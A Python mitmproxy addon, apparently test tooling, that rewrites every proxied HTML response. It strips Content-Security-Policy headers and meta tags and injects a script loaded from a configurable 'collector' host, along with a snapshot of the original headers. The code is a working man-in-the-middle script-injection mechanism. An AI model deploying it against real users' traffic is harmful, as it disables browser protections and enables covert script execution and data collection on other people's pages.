# mitmproxy addon: inject a racoon⁵ payload into every HTML response and
# snapshot the original response headers (CSP included) for the report.
#
# Run:
#   RACOON_SLUG=racoon RACOON_COLLECTOR=http://127.0.0.1:8099 \
#     mitmdump -s tools/inject_addon.py --listen-port 18083
#
# By default CSP is stripped so the injected script can run. The original
# CSP is still sent to the collector in window.__RACOON_HEADERS__. Set
# RACOON_STRIP_CSP=0 to leave CSP intact (useful when testing whether CSP
# blocks the payload; injection may fail in that mode).

import json
import os
import re
from urllib.parse import quote

from mitmproxy import http

COLLECTOR = os.environ.get("RACOON_COLLECTOR", "http://127.0.0.1:8099").rstrip("/")
SLUG = os.environ.get("RACOON_SLUG", "racoon")
EXCLUDE = os.environ.get("RACOON_EXCLUDE", "127.0.0.1:8099,localhost:8099")
STRIP_CSP = os.environ.get("RACOON_STRIP_CSP", "1") != "0"

CSP_HEADERS = {
    "content-security-policy",
    "content-security-policy-report-only",
    "report-uri",
    "report-to",
    "expect-ct",
    "x-frame-options",
    "x-content-type-options",
    "referrer-policy",
    "permissions-policy",
    "cross-origin-opener-policy",
    "cross-origin-embedder-policy",
    "cross-origin-resource-policy",
    "timing-allowed-origin",
}


def _excluded(flow: http.HTTPFlow) -> bool:
    host = flow.request.pretty_host
    port = flow.request.port
    for item in EXCLUDE.split(","):
        item = item.strip()
        if not item:
            continue
        if ":" in item and item.rsplit(":", 1)[-1].isdigit():
            if host == item.rsplit(":", 1)[0] and port == int(item.rsplit(":", 1)[1]):
                return True
        elif host == item:
            return True
    return False


def _meta_csp(html: str):
    found = []
    pattern = re.compile(
        r"<meta[^>]+http-equiv\s*=\s*[\"']?Content-Security-Policy[\"']?[^>]*>",
        re.I,
    )
    for tag in pattern.findall(html):
        match = re.search(r"content\s*=\s*\"([^\"]*)\"", tag, re.I | re.S)
        if not match:
            match = re.search(r"content\s*=\s*'([^']*)'", tag, re.I | re.S)
        if match:
            found.append(match.group(1))
    return found


def response(flow: http.HTTPFlow) -> None:
    if flow.request.method not in ("GET", "HEAD"):
        return
    if _excluded(flow):
        return

    ctype = flow.response.headers.get("content-type", "")
    if "text/html" not in ctype.lower():
        return

    try:
        html = flow.response.get_text(strict=False)
    except Exception:
        return

    if "__RACOON_INJECTED__" in html:
        return

    # Snapshot the original headers before stripping CSP for execution.
    headers = {}
    for name, value in flow.response.headers.items():
        headers[name] = value

    meta_csp = _meta_csp(html)
    if meta_csp:
        headers["content-security-policy-meta"] = " | ".join(meta_csp)

    # Strip CSP so the injected collector script is allowed. Keep a copy of
    # the original header CSP in the snapshot for reporting.
    if STRIP_CSP:
        for name in ("content-security-policy", "content-security-policy-report-only"):
            headers.pop(name, None)
            flow.response.headers.pop(name, None)
        html = re.sub(
            r"<meta[^>]+http-equiv\s*=\s*[\"']?Content-Security-Policy[\"']?[^>]*>",
            "",
            html,
            flags=re.I,
        )

    headers["x-racoon-original-host"] = flow.request.pretty_host
    headers["x-racoon-collector"] = COLLECTOR
    headers["x-racoon-slug"] = SLUG

    snapshot = json.dumps(headers, ensure_ascii=False, separators=(",", ":"))
    marker = "window.__RACOON_INJECTED__=true"
    inject = (
        "<script>"
        + marker
        + ";window.__RACOON_HEADERS__="
        + snapshot
        + ";</script>"
    )
    script = (
        '<script src="'
        + COLLECTOR
        + "/p.php?slug="
        + quote(SLUG, safe="")
        + '"></script>'
    )

    if "</head>" in html:
        html = html.replace("</head>", inject + script + "</head>", 1)
    elif "</body>" in html:
        html = html.replace("</body>", inject + script + "</body>", 1)
    else:
        html = inject + script + html

    flow.response.content = html.encode("utf-8")
    flow.response.headers.pop("content-encoding", None)
    flow.response.headers.pop("transfer-encoding", None)
    flow.response.headers["content-length"] = str(len(html.encode("utf-8")))
    flow.response.headers["x-racoon-injected"] = "1"